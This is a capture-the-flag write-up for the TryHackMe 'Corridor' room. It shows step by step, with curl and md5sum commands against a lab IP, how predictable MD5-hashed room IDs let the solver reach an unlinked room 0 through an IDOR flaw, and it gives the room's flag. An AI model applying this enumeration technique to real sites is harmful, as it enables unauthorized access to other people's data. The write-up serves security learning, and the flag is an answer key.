# Corridor — TryHackMe Writeup

**Challenge:** Corridor  
**Category:** Web  
**Difficulty:** Easy  
**Platform:** TryHackMe  
**Room:** [tryhackme.com/room/corridor](https://tryhackme.com/room/corridor)  
**Target OS:** Linux  
**Solver:** zham

**Flags:**
- Flag: `flag{2477ef02448ad9156661ac40a6b8862e}`

---

## Description

"Can you escape the Corridor?"

A challenge focused on **IDOR (Insecure Direct Object Reference)**. The app presents a corridor with doors — each door links to a URL endpoint using a hexadecimal value that looks like a hash. The goal is to find a hidden room you were never supposed to access.

---

## Prerequisites

- Kali Linux
- TryHackMe VPN connected
- Tools: `curl`, `md5sum`

---

## Step 1: Explore the Web App

```bash
curl http://10.49.171.168
```

**Result:**
The page is an image map of a corridor with 13 doors. Each door links to a URL using a hash value:
```
c4ca4238a0b923820dcc509a6f75849b
c81e728d9d4c2f636f067f89cc14862c
eccbc87e4b5ce2fe28308fd9f2a7baf3
...and so on
```

These look like MD5 hashes. The challenge description hints they are hashes of numbers.

---

## Step 2: Identify the Pattern

Verify that the hashes are MD5 of numbers 1–13:

```bash
echo -n "1" | md5sum   # c4ca4238a0b923820dcc509a6f75849b ✅
echo -n "2" | md5sum   # c81e728d9d4c2f636f067f89cc14862c ✅
echo -n "3" | md5sum   # eccbc87e4b5ce2fe28308fd9f2a7baf3 ✅
```

✅ Confirmed — each door is the MD5 hash of its room number (1 to 13).

---

## Step 3: Try the Hidden Room (IDOR)

The corridor shows doors 1–13 but never links to room **0**. Generate the MD5 hash of `0`:

```bash
echo -n "0" | md5sum
```

**Result:**
```
cfcd208495d565ef66e7dff9f98764da
```

Access the hidden room:
```bash
curl http://10.49.171.168/cfcd208495d565ef66e7dff9f98764da
```

**Result:**
```html
<h1>
    flag{2477ef02448ad9156661ac40a6b8862e}
</h1>
```

✅ **Flag: `flag{2477ef02448ad9156661ac40a6b8862e}`**

**Why this works:** The app uses MD5 hashes as object references for each room. It never validates whether the user is supposed to access a given room — it just serves whatever hash is in the URL. This is a classic IDOR vulnerability. Room 0 exists on the server but was never linked in the corridor.

---

## All Flags Summary

| Flag | Location | Value |
|------|----------|-------|
| Flag | Hidden room `/cfcd208495d565ef66e7dff9f98764da` (MD5 of 0) | `flag{2477ef02448ad9156661ac40a6b8862e}` |

---

## Attack Chain Summary

```
curl http://10.49.171.168 → 13 doors with hash-based URLs
   ↓
Identify hashes as MD5 of numbers 1–13
   ↓
Generate MD5 of 0 → cfcd208495d565ef66e7dff9f98764da
   ↓
curl /cfcd208495d565ef66e7dff9f98764da → flag
```

---

## Tools Used

| Tool | Purpose |
|------|---------|
| `curl` | Send HTTP requests and read responses |
| `md5sum` | Generate MD5 hash of a number |

---

## Key Takeaways

1. **Always examine URL patterns** — hash-looking values in URLs are a strong hint for IDOR
2. **MD5 is not security** — using MD5 hashes of predictable values (like sequential numbers) gives a false sense of obscurity
3. **Try boundary values** — always test 0, -1, or values outside the expected range when you find sequential object references
4. **IDOR doesn't need authentication** — the server never checked if room 0 was supposed to be accessible, it just served it
